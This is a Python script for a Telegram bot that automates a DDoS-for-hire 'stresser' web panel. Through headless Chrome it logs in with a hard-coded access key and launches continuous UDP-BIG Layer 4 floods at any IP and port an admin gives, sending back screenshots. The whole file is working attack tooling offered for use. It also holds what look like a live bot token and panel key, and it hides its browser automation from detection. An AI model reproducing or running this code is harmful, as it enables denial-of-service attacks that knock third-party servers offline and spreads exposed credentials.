#!/usr/bin/python3
"""
RETROSTRESS ATTACK BOT - COMPLETE FIXED VERSION
UDP-BIG | Continuous Mode | Auto Browser | Production Ready
"""

import os
import sys
import time
import telebot
import requests
import datetime
import threading
import traceback
import subprocess
import re
import webbrowser

# ============ SELENIUM IMPORTS ============
try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.chrome.service import Service
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.webdriver.common.keys import Keys
    from selenium.webdriver.support.ui import Select
    from selenium.common.exceptions import StaleElementReferenceException, TimeoutException, NoSuchElementException
    from webdriver_manager.chrome import ChromeDriverManager
    HAS_SELENIUM = True
    print("✅ Selenium loaded successfully")
except ImportError as e:
    HAS_SELENIUM = False
    print(f"❌ Selenium not installed: {e}")
    print("📌 Run: pip install selenium webdriver-manager")
    sys.exit(1)
except Exception as e:
    HAS_SELENIUM = False
    print(f"❌ Selenium error: {e}")
    sys.exit(1)

# ============ CONFIGURATION ============
# 🔥🔥🔥 APNA BOT TOKEN YAHAN DAALEIN 🔥🔥🔥
BOT_TOKEN = '8857682534:AAHhle61GSGJqF-63n0XB09mGbKuqkxsa2A'  # <-- ISKO CHANGE KARO!

# 🔥🔥🔥 APNA TELEGRAM ID YAHAN DAALEIN 🔥🔥🔥
admin_id = [
    "1587716218",  # Admin 1
    "7991089626"   # Admin 2
    # Apna ID yahan add karo
]

PANEL_LINK = "https://retrostress.net/panel"
ACCESS_KEY = "4be65d3b3adc48d38be8c37245c8e61fba1fc4efc2114149a2adbdc2a8439946"

METHOD = "UDP-BIG"
DURATION = "30"
SIZE = "1024"
BANDWIDTH = "1"

LOG_FILE = "log.txt"

# ============ GLOBAL VARIABLES ============
bot = None
driver = None
driver_lock = threading.Lock()

attack_data = {
    "running": False,
    "target": "",
    "port": "",
    "thread": None,
    "stop_flag": False,
    "message_id": None,
    "chat_id": None,
    "attack_count": 0
}

# ============ LOGGING ============
def log(user_id, cmd, target, port):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(f"{datetime.datetime.now()} | User:{user_id} | {cmd} | {target}:{port}\n")
    except:
        pass

# ============ CHROME CHECK ============
def check_chrome():
    """Check if Chrome is installed"""
    try:
        result = subprocess.run(['chromium-browser', '--version'], 
                               capture_output=True, text=True)
        if result.returncode == 0:
            print(f"✅ Chrome found: {result.stdout.strip()}")
            return True
    except:
        pass
    
    try:
        result = subprocess.run(['google-chrome', '--version'], 
                               capture_output=True, text=True)
        if result.returncode == 0:
            print(f"✅ Chrome found: {result.stdout.strip()}")
            return True
    except:
        pass
    
    print("⚠️ Chrome not found!")
    return False

def install_chrome():
    """Auto-install Chrome"""
    print("📦 Installing Chrome...")
    try:
        subprocess.run(['sudo', 'apt', 'update'], check=True, capture_output=True)
        subprocess.run(['sudo', 'apt', 'install', '-y', 'chromium-browser'], 
                      check=True, capture_output=True)
        print("✅ Chrome installed successfully!")
        return True
    except Exception as e:
        print(f"❌ Chrome installation failed: {e}")
        print("📌 Please install manually: sudo apt install chromium-browser -y")
        return False

# ============ DRIVER MANAGEMENT ============
def get_driver():
    global driver
    with driver_lock:
        if driver is None:
            if not HAS_SELENIUM:
                raise Exception("Selenium not available")
            
            # Check Chrome
            if not check_chrome():
                print("📦 Attempting to install Chrome...")
                if not install_chrome():
                    raise Exception("Chrome not installed and auto-install failed")
            
            print("🚀 Initializing Chrome driver...")
            print("🌐 Opening browser in headless mode...")
            
            try:
                options = Options()
                options.add_argument('--headless=new')
                options.add_argument('--no-sandbox')
                options.add_argument('--disable-dev-shm-usage')
                options.add_argument('--window-size=1920,1080')
                options.add_argument('--disable-gpu')
                options.add_argument('--disable-blink-features=AutomationControlled')
                options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
                options.add_experimental_option("excludeSwitches", ["enable-automation"])
                options.add_experimental_option('useAutomationExtension', False)
                
                service = Service(ChromeDriverManager().install())
                driver = webdriver.Chrome(service=service, options=options)
                driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
                
                print("✅ Chrome driver initialized")
                
                # Open panel
                print(f"🌐 Opening panel: {PANEL_LINK}")
                driver.get(PANEL_LINK)
                time.sleep(3)
                
                # Login
                try:
                    key_input = WebDriverWait(driver, 10).until(
                        EC.presence_of_element_located((By.CSS_SELECTOR, 
                            "input[type='password'], input[name='key'], input[placeholder*='key']"))
                    )
                    key_input.clear()
                    key_input.send_keys(ACCESS_KEY)
                    key_input.send_keys(Keys.RETURN)
                    time.sleep(5)
                    print("✅ Logged into panel")
                except Exception as e:
                    print(f"⚠️ Login skipped: {e}")
                
                driver.get(f"{PANEL_LINK}/tests")
                time.sleep(2)
                print("✅ Driver ready")
                
            except Exception as e:
                print(f"❌ Driver init failed: {e}")
                raise
        
        return driver

def reset_driver():
    global driver
    with driver_lock:
        if driver:
            try:
                driver.get(f"{PANEL_LINK}/tests/new")
                time.sleep(2)
                print("🔄 Driver reset")
            except:
                try:
                    driver.quit()
                except:
                    pass
                driver = None

def cleanup_driver():
    global driver
    with driver_lock:
        if driver:
            try:
                driver.quit()
                print("🧹 Driver cleaned up")
            except:
                pass
            driver = None

# ============ WEB PANEL ATTACK ============
def web_panel_attack(target, port):
    if not HAS_SELENIUM:
        return False, "Selenium not available"
    
    try:
        driver = get_driver()
        print(f"🎯 Starting attack on {target}:{port}")
        
        driver.get(f"{PANEL_LINK}/tests/new")
        time.sleep(3)
        
        # Fill Target IP
        try:
            ip_inp = WebDriverWait(driver, 5).until(
                EC.presence_of_element_located((By.XPATH, 
                    "//input[contains(@placeholder, 'IP') or contains(@name, 'target')]"))
            )
            ip_inp.clear()
            ip_inp.send_keys(target)
            print(f"✅ IP filled: {target}")
        except:
            try:
                ip_inp = driver.find_element(By.CSS_SELECTOR, "input[name='target']")
                ip_inp.clear()
                ip_inp.send_keys(target)
                print(f"✅ IP filled: {target}")
            except:
                print("⚠️ IP field not found")
        
        time.sleep(0.5)
        
        # Fill Port
        try:
            port_inp = driver.find_element(By.XPATH, 
                "//input[contains(@placeholder, 'Port') or contains(@name, 'port')]")
            port_inp.clear()
            port_inp.send_keys(port)
            print(f"✅ Port filled: {port}")
        except:
            try:
                port_inp = driver.find_element(By.CSS_SELECTOR, "input[name='port']")
                port_inp.clear()
                port_inp.send_keys(port)
                print(f"✅ Port filled: {port}")
            except:
                print("⚠️ Port field not found")
        
        time.sleep(0.5)
        
        # Fill Duration
        try:
            dur_inp = driver.find_element(By.XPATH, 
                "//input[contains(@placeholder, 'Duration') or contains(@name, 'duration')]")
            dur_inp.clear()
            dur_inp.send_keys(DURATION)
            print(f"✅ Duration set: {DURATION}s")
        except:
            try:
                dur_inp = driver.find_element(By.CSS_SELECTOR, "input[name='duration']")
                dur_inp.clear()
                dur_inp.send_keys(DURATION)
                print(f"✅ Duration set: {DURATION}s")
            except:
                print("⚠️ Duration field not found")
        
        time.sleep(0.5)
        
        # ============ SELECT LAYER 4 ============
        try:
            layer4 = driver.find_element(By.XPATH, "//*[contains(text(), 'LAYER 4')]")
            layer4.click()
            print("✅ Layer 4 selected")
        except:
            try:
                layer4 = driver.find_element(By.XPATH, "//*[contains(text(), 'Layer 4')]")
                layer4.click()
                print("✅ Layer 4 selected")
            except:
                try:
                    layer4 = driver.find_element(By.XPATH, "//button[contains(text(), '4')]")
                    layer4.click()
                    print("✅ Layer 4 selected")
                except:
                    print("⚠️ Layer 4 not found")
        
        time.sleep(0.5)
        
        # ============ SELECT UDP-BIG ============
        try:
            # Try direct UDP button
            udp = driver.find_element(By.XPATH, "//*[contains(text(), 'UDP')]")
            udp.click()
            print("✅ UDP method selected")
        except:
            try:
                # Try dropdown
                m_select = driver.find_element(By.XPATH, 
                    "//select[contains(@name, 'method') or contains(@id, 'method')]")
                select = Select(m_select)
                try:
                    select.select_by_visible_text("UDP-BIG")
                    print("✅ UDP-BIG selected from dropdown")
                except:
                    try:
                        select.select_by_value("udp-big")
                        print("✅ UDP-BIG selected by value")
                    except:
                        select.select_by_index(1)
                        print("✅ UDP-BIG selected by index")
            except:
                try:
                    m_select = driver.find_element(By.CSS_SELECTOR, "select[name='method']")
                    select = Select(m_select)
                    select.select_by_index(1)
                    print("✅ UDP-BIG selected")
                except:
                    try:
                        # Try input field
                        m_inp = driver.find_element(By.XPATH, "//input[contains(@placeholder, 'Method')]")
                        m_inp.clear()
                        m_inp.send_keys("UDP-BIG")
                        print("✅ UDP-BIG entered")
                    except:
                        print("⚠️ Method selection failed")
        
        time.sleep(0.5)
        
        # ============ CLICK START ============
        try:
            start_btn = WebDriverWait(driver, 5).until(
                EC.element_to_be_clickable((By.XPATH, 
                    "//button[contains(text(), 'Start') or contains(text(), 'Launch')]"))
            )
            start_btn.click()
            print("✅ Start button clicked - Attack launched! 🚀")
        except:
            try:
                start_btn = driver.find_element(By.CSS_SELECTOR, "button[type='submit']")
                start_btn.click()
                print("✅ Start button clicked - Attack launched! 🚀")
            except:
                try:
                    start_btn = driver.find_element(By.XPATH, "//button[contains(@class, 'start')]")
                    start_btn.click()
                    print("✅ Start button clicked - Attack launched! 🚀")
                except:
                    print("⚠️ Start button not found")
        
        time.sleep(2)
        
        # ============ TAKE SCREENSHOT ============
        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        filename = f"attack_{target}_{port}_{timestamp}.png"
        driver.save_screenshot(filename)
        print(f"📸 Screenshot saved: {filename}")
        
        reset_driver()
        
        return True, {"screenshot": filename, "target": target, "port": port}
        
    except Exception as e:
        print(f"❌ Attack error: {traceback.format_exc()}")
        try:
            reset_driver()
        except:
            pass
        return False, f"Error: {str(e)[:150]}"

# ============ CONTINUOUS ATTACK LOOP ============
def attack_loop():
    while not attack_data["stop_flag"]:
        target = attack_data["target"]
        port = attack_data["port"]
        
        if not target or not port:
            break
        
        attack_data["attack_count"] += 1
        count = attack_data["attack_count"]
        
        print(f"\n{'='*50}")
        print(f"🔄 Starting Attack #{count}")
        print(f"🎯 Target: {target}:{port}")
        print(f"⚡ Method: {METHOD}")
        print(f"{'='*50}")
        
        # Update status
        try:
            bot.edit_message_text(
                chat_id=attack_data["chat_id"],
                message_id=attack_data["message_id"],
                text=f"🟢 **ATTACK RUNNING** 🚀\n\n"
                     f"🎯 `{target}:{port}`\n"
                     f"⚡ `{METHOD}` | ⏱ `{DURATION}s`\n"
                     f"🔄 **Attack #{count}** starting...\n\n"
                     f"🌐 Browser open ho raha hai...\n\n"
                     f"📌 `/stop` se rok sakte hain")
        except:
            pass
        
        # Launch attack
        success, result = web_panel_attack(target, port)
        
        if success and isinstance(result, dict) and "screenshot" in result:
            # Send screenshot
            if os.path.exists(result["screenshot"]):
                try:
                    with open(result["screenshot"], 'rb') as photo:
                        bot.send_photo(
                            attack_data["chat_id"], photo,
                            caption=f"✅ Attack #{count} Launched!\n"
                                    f"🎯 `{result['target']}:{result['port']}` | ⚡ `{METHOD}`\n"
                                    f"🌐 Browser: Chrome (Headless)")
                    print(f"📤 Screenshot sent to Telegram")
                except Exception as e:
                    print(f"⚠️ Photo send error: {e}")
                try:
                    os.remove(result["screenshot"])
                except:
                    pass
            
            # Update status
            try:
                bot.edit_message_text(
                    chat_id=attack_data["chat_id"],
                    message_id=attack_data["message_id"],
                    text=f"🟢 **ATTACK RUNNING** 🚀\n\n"
                         f"🎯 `{target}:{port}`\n"
                         f"⚡ `{METHOD}` | ⏱ `{DURATION}s`\n"
                         f"✅ **Attack #{count}** - Launched!\n"
                         f"⏳ Next attack in 5 seconds...\n\n"
                         f"🌐 Browser: Active\n\n"
                         f"📌 `/stop` se rok sakte hain")
            except:
                pass
        else:
            error_msg = result if isinstance(result, str) else "Unknown error"
            print(f"⚠️ Attack failed: {error_msg}")
            
            try:
                bot.edit_message_text(
                    chat_id=attack_data["chat_id"],
                    message_id=attack_data["message_id"],
                    text=f"🟢 **ATTACK RUNNING** 🚀\n\n"
                         f"🎯 `{target}:{port}`\n"
                         f"⚡ `{METHOD}` | ⏱ `{DURATION}s`\n"
                         f"⚠️ Attack #{count} failed, retrying...\n"
                         f"⏳ Next attempt in 5 seconds...\n\n"
                         f"📌 `/stop` se rok sakte hain")
            except:
                pass
        
        # Wait with stop check
        for _ in range(5):
            if attack_data["stop_flag"]:
                break
            time.sleep(1)
    
    # Loop ended
    attack_data["running"] = False
    try:
        bot.edit_message_text(
            chat_id=attack_data["chat_id"],
            message_id=attack_data["message_id"],
            text=f"🔴 **ATTACK STOPPED** 🛑\n\n"
                 f"🎯 `{attack_data['target']}:{attack_data['port']}`\n"
                 f"⚡ `{METHOD}`\n"
                 f"📊 **Total Attacks:** `{attack_data['attack_count']}`\n\n"
                 f"✅ Stopped by user command.\n\n"
                 f"📌 `/attack <IP> <PORT>` se dobara start karein")
    except:
        pass

# ============ TELEGRAM COMMANDS ============
def setup_bot_handlers():
    """Setup all bot command handlers"""
    global bot
    
    @bot.message_handler(commands=['attack'])
    def attack_command(message):
        uid = str(message.chat.id)
        
        if uid not in admin_id:
            bot.reply_to(message, "❌ Sirf admin!")
            return
        
        if attack_data["running"]:
            bot.reply_to(message, 
                f"⚠️ **Attack already running!**\n\n"
                f"🎯 `{attack_data['target']}:{attack_data['port']}`\n"
                f"📊 **Attacks done:** `{attack_data['attack_count']}`\n\n"
                f"Pehle `/stop` karo phir naya start karo.")
            return
        
        parts = message.text.split()
        if len(parts) != 3:
            bot.reply_to(message, 
                "❌ **Sirf IP aur PORT do:**\n"
                "`/attack <IP> <PORT>`\n\n"
                "**Example:**\n"
                "`/attack 1.2.3.4 443`\n"
                "`/attack 1.2.3.4 80`\n\n"
                f"⚡ `{METHOD}` | `{DURATION}s` | Continuous Mode 🔄\n"
                f"🛑 `/stop` se rok sakte hain")
            return
        
        target = parts[1]
        port = parts[2]
        
        # Validate IP
        ip_parts = target.split('.')
        if len(ip_parts) != 4:
            bot.reply_to(message, "❌ Invalid IP format! Use: x.x.x.x")
            return
        
        try:
            for part in ip_parts:
                if not (0 <= int(part) <= 255):
                    bot.reply_to(message, "❌ Invalid IP! Each part must be 0-255")
                    return
        except:
            bot.reply_to(message, "❌ Invalid IP format! Use: x.x.x.x")
            return
        
        # Validate port
        try:
            port_num = int(port)
            if not (1 <= port_num <= 65535):
                bot.reply_to(message, "❌ Invalid port! Use: 1-65535")
                return
        except:
            bot.reply_to(message, "❌ Invalid port! Must be a number")
            return
        
        log(uid, '/attack', target, port)
        
        if not HAS_SELENIUM:
            bot.reply_to(message, "❌ Selenium not available. Run: pip install selenium webdriver-manager")
            return
        
        try:
            reset_driver()
        except Exception as e:
            bot.reply_to(message, f"⚠️ Driver error: {e}")
            return
        
        attack_data["running"] = True
        attack_data["target"] = target
        attack_data["port"] = port
        attack_data["stop_flag"] = False
        attack_data["attack_count"] = 0
        attack_data["chat_id"] = message.chat.id
        
        msg = bot.reply_to(message, 
            f"🟢 **STARTING CONTINUOUS ATTACK** 🚀\n\n"
            f"🎯 `{target}:{port}`\n"
            f"⚡ `{METHOD}` | ⏱ `{DURATION}s`\n"
            f"🔄 Mode: **Continuous** (auto-repeat)\n\n"
            f"🌐 Browser automatically open hoga...\n"
            f"🔑 Panel login ho raha hai...\n"
            f"📝 Form fill ho raha hai...\n"
            f"🚀 Attack launch hone wala hai!\n\n"
            f"⏳ Pehla attack start ho raha hai...")
        
        attack_data["message_id"] = msg.message_id
        
        thread = threading.Thread(target=attack_loop, daemon=True)
        attack_data["thread"] = thread
        thread.start()

    @bot.message_handler(commands=['stop'])
    def stop_command(message):
        uid = str(message.chat.id)
        
        if uid not in admin_id:
            bot.reply_to(message, "❌ Sirf admin!")
            return
        
        if not attack_data["running"]:
            bot.reply_to(message, "❌ **Koi attack nahi chal raha.**\n\n`/attack <IP> <PORT>` se start karein.")
            return
        
        attack_data["stop_flag"] = True
        
        bot.reply_to(message, 
            f"🛑 **STOPPING ATTACK...**\n\n"
            f"🎯 `{attack_data['target']}:{attack_data['port']}`\n"
            f"📊 **Attacks completed:** `{attack_data['attack_count']}`\n\n"
            f"⏳ Current attack khatam hote hi stop ho jayega...")

    @bot.message_handler(commands=['status'])
    def status_command(message):
        uid = str(message.chat.id)
        
        if uid not in admin_id:
            bot.reply_to(message, "❌ Sirf admin!")
            return
        
        if attack_data["running"]:
            bot.reply_to(message, 
                f"🟢 **ATTACK RUNNING** 🚀\n\n"
                f"🎯 `{attack_data['target']}:{attack_data['port']}`\n"
                f"⚡ `{METHOD}` | ⏱ `{DURATION}s`\n"
                f"📊 **Attacks done:** `{attack_data['attack_count']}`\n"
                f"🌐 Browser: Active\n\n"
                f"🛑 `/stop` se rok sakte hain")
        else:
            bot.reply_to(message, 
                f"🔴 **No attack running**\n\n"
                f"📌 `/attack <IP> <PORT>` se start karein")

    @bot.message_handler(commands=['panel'])
    def panel_command(message):
        if str(message.chat.id) not in admin_id:
            bot.reply_to(message, "❌ Sirf admin!")
            return
        
        try:
            r = requests.get("https://retrostress.net/", timeout=10)
            if r.status_code == 200:
                bot.reply_to(message, 
                    f"✅ retrostress.net 🟢 ONLINE\n"
                    f"⚡ `{METHOD}` | `{DURATION}s` | Continuous Mode 🔄\n\n"
                    f"📌 `/attack <IP> <PORT>`\n"
                    f"📌 `/stop` - Rokne ke liye\n"
                    f"📌 `/status` - Check karne ke liye")
            else:
                bot.reply_to(message, f"⚠️ Panel Status: {r.status_code}")
        except:
            bot.reply_to(message, "❌ retrostress.net DOWN 🔴")

    @bot.message_handler(commands=['start', 'help'])
    def help_command(message):
        bot.reply_to(message,
            "🙏🏻 **CONTINUOUS ATTACK BOT** 🔄\n\n"
            "**Commands:**\n"
            "`/attack <IP> <PORT>` - Continuous attack start\n"
            "`/stop` - Attack rokne ke liye\n"
            "`/status` - Attack status check\n"
            "`/panel` - Panel status check\n"
            "`/ping` - Bot alive check\n"
            "`/id` - Apna Telegram ID\n\n"
            "**Kaise kaam karta hai:**\n"
            "1️⃣ `/attack 1.2.3.4 443` karo\n"
            "2️⃣ 🌐 Browser automatically open hoga\n"
            "3️⃣ 🔑 Panel par login karega\n"
            "4️⃣ 📝 Layer 4 select karega\n"
            "5️⃣ ⚡ UDP-BIG select karega\n"
            "6️⃣ 🚀 Attack launch karega (30s)\n"
            "7️⃣ 🔄 Khatam hote hi naya attack apne aap\n"
            "8️⃣ 📸 Har attack ka screenshot aayega\n"
            "9️⃣ 🛑 `/stop` karo to ruk jayega\n\n"
            f"⚡ `{METHOD}` | `{DURATION}s` | Continuous 🔄\n"
            "🛑 `/stop` se rok sakte hain")

    @bot.message_handler(commands=['ping'])
    def ping_command(message):
        status = "🟢 Attack active" if attack_data["running"] else "🔴 Idle"
        bot.reply_to(message, f"🏓 Pong! {status} ✅")

    @bot.message_handler(commands=['id'])
    def id_command(message):
        bot.reply_to(message, f"🆔 `{str(message.chat.id)}`")

# ============ MAIN ============
if __name__ == "__main__":
    print("=" * 60)
    print("🤖 RETROSTRESS ATTACK BOT - COMPLETE FIXED")
    print("=" * 60)
    
    # ============ CHECK BOT TOKEN ============
    if BOT_TOKEN == 'YOUR_BOT_TOKEN_HERE':
        print("❌❌❌ ERROR: Bot token not set! ❌❌❌")
        print("=" * 60)
        print("📌 How to fix:")
        print("1. Edit the file and change:")
        print("   BOT_TOKEN = 'YOUR_BOT_TOKEN_HERE'")
        print("   to:")
        print("   BOT_TOKEN = 'YOUR_ACTUAL_BOT_TOKEN'")
        print("")
        print("2. OR use environment variable:")
        print("   export BOT_TOKEN='YOUR_ACTUAL_BOT_TOKEN'")
        print("=" * 60)
        sys.exit(1)
    
    print(f"📝 Bot Token: ✅ Set")
    
    # ============ CHECK SELENIUM ============
    if not HAS_SELENIUM:
        print("❌ Selenium not available!")
        print("📌 Run: pip install selenium webdriver-manager")
        sys.exit(1)
    
    # ============ INITIALIZE BOT ============
    try:
        bot = telebot.TeleBot(BOT_TOKEN)
        print("✅ Bot initialized successfully")
    except Exception as e:
        print(f"❌ Bot initialization failed: {e}")
        sys.exit(1)
    
    # ============ SETUP HANDLERS ============
    try:
        setup_bot_handlers()
        print("✅ Command handlers registered")
    except Exception as e:
        print(f"❌ Handler setup failed: {e}")
        sys.exit(1)
    
    # ============ SHOW STATUS ============
    print(f"⚡ Method: {METHOD}")
    print(f"⏱ Duration: {DURATION}s per attack")
    print(f"🔄 Mode: Continuous (auto-repeat)")
    print(f"🛑 Stop: /stop command")
    print(f"👤 Admins: {admin_id}")
    print(f"🌐 Selenium: {'✅' if HAS_SELENIUM else '❌'}")
    print(f"🌐 Browser: Chrome (Headless Mode)")
    print(f"📝 Log File: {LOG_FILE}")
    print("=" * 60)
    print("✅ Bot is running! Press Ctrl+C to stop")
    print("📌 Send /attack <IP> <PORT> to start")
    print("=" * 60)
    
    # ============ START BOT POLLING ============
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except KeyboardInterrupt:
            print("\n🛑 Shutting down...")
            cleanup_driver()
            print("👋 Goodbye!")
            break
        except Exception as e:
            print(f"⚠️ Bot error: {e}")
            time.sleep(5)